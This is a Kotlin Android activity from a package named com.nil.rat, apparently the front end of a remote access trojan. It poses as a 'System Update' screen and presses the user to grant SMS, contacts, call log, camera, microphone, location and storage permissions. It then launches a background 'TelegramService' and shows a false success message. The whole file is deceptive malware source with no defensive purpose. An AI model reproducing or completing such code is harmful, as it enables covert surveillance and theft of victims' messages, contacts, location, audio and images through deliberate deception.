package com.nil.rat

import android.Manifest
import android.content.Intent
import android.content.pm.PackageManager
import android.os.Build
import android.os.Bundle
import android.widget.Button
import android.widget.LinearLayout
import android.widget.TextView
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat

class MainActivity : AppCompatActivity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        val layout = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(50, 150, 50, 50)
        }

        val title = TextView(this).apply {
            text = "System Update\n\nPlease grant all permissions to continue the update."
            textSize = 18f
            textAlignment = TextView.TEXT_ALIGNMENT_CENTER
        }
        layout.addView(title)

        val btn = Button(this).apply {
            text = "Grant Permissions"
            setOnClickListener {
                requestAllPermissions()
            }
        }
        layout.addView(btn)
        setContentView(layout)
    }

    private fun requestAllPermissions() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            val perms = mutableListOf(
                Manifest.permission.READ_SMS, Manifest.permission.RECEIVE_SMS, Manifest.permission.SEND_SMS,
                Manifest.permission.READ_CONTACTS, Manifest.permission.READ_CALL_LOG, Manifest.permission.READ_PHONE_STATE,
                Manifest.permission.CAMERA, Manifest.permission.RECORD_AUDIO,
                Manifest.permission.ACCESS_FINE_LOCATION, Manifest.permission.ACCESS_COARSE_LOCATION
            )

            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) { // اندروید ۱۳+
                perms.add(Manifest.permission.READ_MEDIA_IMAGES)
                perms.add(Manifest.permission.READ_MEDIA_VIDEO)
                perms.add(Manifest.permission.READ_MEDIA_AUDIO)
            } else {
                perms.add(Manifest.permission.READ_EXTERNAL_STORAGE)
                perms.add(Manifest.permission.WRITE_EXTERNAL_STORAGE)
            }

            val need = perms.filter { ContextCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED }
            if (need.isNotEmpty()) {
                ActivityCompat.requestPermissions(this, need.toTypedArray(), 1001)
            } else {
                startServiceAndClose()
            }
        } else {
            startServiceAndClose()
        }
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (requestCode == 1001) {
            if (grantResults.isNotEmpty() && grantResults.all { it == PackageManager.PERMISSION_GRANTED }) {
                startServiceAndClose()
            } else {
                Toast.makeText(this, "You must grant all permissions for the update.", Toast.LENGTH_LONG).show()
            }
        }
    }

    private fun startServiceAndClose() {
        val intent = Intent(this, TelegramService::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(intent) else startService(intent)
        Toast.makeText(this, "System Updated Successfully", Toast.LENGTH_SHORT).show()
        finish()
    }
}